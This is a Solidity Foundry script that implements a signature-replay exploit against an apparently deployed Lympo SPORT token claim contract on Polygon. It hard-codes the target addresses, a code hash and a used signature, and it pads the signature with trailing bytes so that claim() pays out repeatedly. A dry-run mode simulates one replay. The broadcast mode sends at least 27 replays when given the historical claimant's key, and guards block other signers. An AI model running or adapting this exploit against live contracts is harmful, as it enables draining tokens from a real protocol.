// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

/// Minimal no-dependency cheatcode interface.
interface Vm {
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function addr(uint256 privateKey) external view returns (address);
    function prank(address msgSender) external;
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
}

interface ISportClaim {
    function claim(address token, uint256 amount, uint256 deadline, bytes calldata signature) external;
    function verify(address token, uint256 amount, uint256 deadline, bytes calldata signature) external view returns (bool);
    function usedSig(bytes calldata signature) external view returns (bool);
    function verifyAddress() external view returns (address);
}

/// EX-312 Lympo claim replay — GUARDED DEMO / NO-GO package.
/// Bug is real, but the signed voucher binds msg.sender, so only the historical claimant
/// 0x611909B813359e3FAcC833812559E07dF37E418F can pass verify(). This script:
///   DRY_RUN=1 (default): read-only preflight + one local simulated claim as the historical
///     claimant (state discarded; sends nothing).
///   DRY_RUN=0: requires PRIVATE_KEY whose address equals the historical claimant, then broadcasts
///     the 27 trailing-byte replays. Any other key aborts before any tx is signed/sent.
contract LympoReplay {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant CLAIM = 0xD3d45c8cD27eBD7c7A6dFf85D49b448593EafE9a;
    address constant SPORT = 0x503836c8c3A453c57f58CC99B070F2E78Ec14fC0;
    address constant HISTORICAL_CLAIMANT = 0x611909B813359e3FAcC833812559E07dF37E418F;
    address constant VERIFY_ADDRESS = 0x57765e6916408c2AC49ff84a8fb53d8c48738091;

    uint256 constant TOP_AMOUNT = 7890e18;
    uint256 constant TOP_DEADLINE = 1442397427550;
    uint256 constant TOP_R = 0xb42f3bc3ec45c0cc92b99c37c37ab0ea5e7338d08f415dd9f5edda9177bfb6c7;
    uint256 constant TOP_S = 0x1e4b828bacd4c10f76d3ec222895dc6ed708d71e7489633fc0565c58009771bd;
    bytes32 constant H_CLAIM = 0x2d217d329311ab165416e23c9394589597f4722731913d48e663ed89fdccda0e;

    event Preflight(
        uint256 chainId,
        address claim,
        uint256 claimSportBalance,
        address verifyAddress,
        bool baseUsed,
        bool replayVerifiesForClaimant,
        bool replayVerifiesForOther,
        uint256 replayCount,
        bool dryRun
    );

    function run() external {
        require(block.chainid == 137, "EX-312: chain id must be 137 (Polygon)");
        require(keccak256(CLAIM.code) == H_CLAIM, "EX-312: claim codehash changed");
        require(ISportClaim(CLAIM).verifyAddress() == VERIFY_ADDRESS, "EX-312: verifyAddress changed");

        uint256 claimBal = IERC20(SPORT).balanceOf(CLAIM);
        bytes memory base = abi.encode(uint256(28), TOP_R, TOP_S);
        require(ISportClaim(CLAIM).usedSig(base), "EX-312: base voucher unexpectedly unused");
        uint256 maxIter = claimBal / TOP_AMOUNT;
        require(maxIter >= 27, "EX-312: claim balance below 27x voucher");

        bytes memory firstExt = abi.encodePacked(base, uint256(1));
        vm.prank(HISTORICAL_CLAIMANT);
        bool okClaimant = ISportClaim(CLAIM).verify(SPORT, TOP_AMOUNT, TOP_DEADLINE, firstExt);
        vm.prank(address(0xBEEF));
        bool okOther = ISportClaim(CLAIM).verify(SPORT, TOP_AMOUNT, TOP_DEADLINE, firstExt);
        require(okClaimant, "EX-312: replay does not verify for historical claimant");
        require(!okOther, "EX-312: unexpected: replay verifies for other caller");

        bool dryRun = vm.envOr("DRY_RUN", uint256(1)) != 0;
        emit Preflight(block.chainid, CLAIM, claimBal, VERIFY_ADDRESS, true, okClaimant, okOther, maxIter, dryRun);

        if (dryRun) {
            // Local-only simulation (never broadcast): prove one replay pays the claimant.
            uint256 beforeBal = IERC20(SPORT).balanceOf(HISTORICAL_CLAIMANT);
            vm.prank(HISTORICAL_CLAIMANT);
            ISportClaim(CLAIM).claim(SPORT, TOP_AMOUNT, TOP_DEADLINE, firstExt);
            uint256 afterBal = IERC20(SPORT).balanceOf(HISTORICAL_CLAIMANT);
            require(afterBal - beforeBal == TOP_AMOUNT, "EX-312: simulated replay delta mismatch");
            return;
        }

        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        require(pk != 0, "EX-312: PRIVATE_KEY env required for broadcast");
        require(
            vm.addr(pk) == HISTORICAL_CLAIMANT,
            "EX-312 NO-GO: signer is not the historical claimant 0x611909B813359e3FAcC833812559E07dF37E418F (caller-bound signature cannot be bypassed)"
        );

        vm.startBroadcast(pk);
        for (uint256 i = 1; i <= maxIter; i++) {
            ISportClaim(CLAIM).claim(SPORT, TOP_AMOUNT, TOP_DEADLINE, abi.encodePacked(base, uint256(i)));
        }
        vm.stopBroadcast();
    }
}
